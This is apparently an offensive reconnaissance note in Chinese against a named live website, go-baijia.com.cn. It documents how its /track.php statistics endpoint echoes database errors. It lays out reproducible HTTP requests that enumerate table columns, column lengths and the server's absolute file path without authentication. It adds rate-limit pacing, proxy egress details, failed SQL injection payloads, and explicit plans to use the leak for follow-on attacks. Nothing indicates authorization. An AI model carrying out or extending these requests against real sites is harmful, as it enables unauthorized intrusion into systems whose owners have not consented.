# go-baijia.com.cn /track.php PDO 异常原文回显 → 免认证表结构枚举预言机

## 原理
自研 CMS 统计端点 `/track.php?a=pv` 生产环境 display_errors=On，PDO 异常不捕获不脱敏：
JSON body（site_id/url/post_id 等）与 `X-Forwarded-For` 头直接经 `core/Analytics.php` 落库
（Analytics 表）。构造触发 MySQL 严格模式异常的输入，500 响应回显
`SQLSTATE 码 + MySQL 错误号 + 列名`，构成免认证的表结构枚举预言机。
PHP Warning 路径同时泄露后端绝对路径 `/www/wwwroot/admin.com/core/Analytics.php`（含行号）。

## 前置条件
- 无需账号，公网可达。
- 请求间隔 ≥3s：站点对根域有 200/55690 统一限流伪响应，密集请求会把判据污染成限流页。
- `Content-Type: application/json`，动作参数固定 `a=pv`。
- vid/sid 为 32 位 hex 的 tracker 会话标识，可自造（不影响异常触发）。

## 请求与判据（按顺序执行）

### 0) 基线 —— 确认端点在真实处理（判真基线：非 55690 限流伪响应）
```http
POST /track.php?a=pv HTTP/1.1
Host: go-baijia.com.cn
Content-Type: application/json

{"site_id":"1356","vid":"a1b2c3d4e5f647a8b9c0d1e2f3a4b5c6","sid":"9f8e7d6c5b4a432187654321fedcba09","url":"https://go-baijia.com.cn/","post_id":0}
```
判据：HTTP 200，`{"vid":"...","sid":"..."}`（len=83）= 端点正常写入 tracker 数据。

### 1) site_id 列名泄露（SQLSTATE 01000 / 1265 Data truncated）
同上请求，把 `site_id` 值改为 `"1356'"`：
判据：HTTP 500，`{"error":"SQLSTATE[01000]: Warning: 1265 Data truncated for column 'site_id' at row 1"}`
→ SQLSTATE 码 + MySQL 错误号 + 列名原文回显给客户端。

### 2) url 列长度泄露（SQLSTATE 22001 / 1406 Data too long）
`url` 字段填 2100 字符长串（如 `https://go-baijia.com.cn/` + `a`×2080）：
判据：HTTP 500，`{"error":"SQLSTATE[22001]: String data, right truncated: 1406 Data too long for column 'url' at row 1"}`
→ 同时证明 url 字段落库（Analytics 表 url 列）且列长度上限经异常回显测出（二分可枚举列宽）。

### 3) ip 列泄露 via X-Forwarded-For（服务端信任 XFF）
同基线 body，另加请求头 `X-Forwarded-For: 9.9.9.9.9.9.9.9...`（300 字符）：
判据：HTTP 500，`{"error":"SQLSTATE[22001]: String data, right truncated: 1406 Data too long for column 'ip' at row 1"}`
→ 服务端取客户端 IP 时信任 XFF，XFF 原值落库为 ip 列（列名同样经异常回显泄露）。

### 附带：PHP Warning 泄露绝对路径
缺 `site_id` 字段时不走 PDO 异常，走 PHP Warning 路径：
回显 `Warning: ... /www/wwwroot/admin.com/core/Analytics.php on line 47/61/64`
→ 后端绝对路径 + 文件名 + 行号泄露。

## 已实证枚举出的 schema（截至 2026-11-03）
- Analytics 表三列：`site_id`、`url`、`ip`
- 后端绝对路径：`/www/wwwroot/admin.com/core/Analytics.php`（line 47/61/64）

## 失败时的常见原因
- 响应是 200 + 55690 长度页面 = 命中统一限流伪响应 → 间隔拉到 ≥3s 重试。
- 缺 `site_id` 字段 → 走 PHP Warning 路径，泄露绝对路径而非 SQLSTATE。
- 500 泄露消失 = 生产已关 display_errors / 改 PDO ERRMODE / 加了错误拦截中间件（本条证伪条件）。
- 网络层：实测出口为 mihomo `127.0.0.1:17890`，域名走系统解析；换出口后基线先重打。

## 边界（负面情报，别再走）
SQL 注入已证伪：同一端点带单引号 / `extractvalue()` / `updatexml()` / `SLEEP(7)` 的载荷
全部被当纯文本数据处理，响应延时与基线一致（无延时差）→ 全 prepared 绑定。
本缺陷价值 = 信息泄露 + 为后续攻击（越权 / 后台路径爆破 / schema 侦察）提供免认证信道。

## 实测出处
2026-11-03，macOS 本机 curl 直连（经 mihomo 127.0.0.1:17890 出口），UA=$ARTEX_UA，
请求间隔 3.2s，三轮报错回显均稳定复现；原始响应存档于任务 #4 工作目录 resp_*.txt。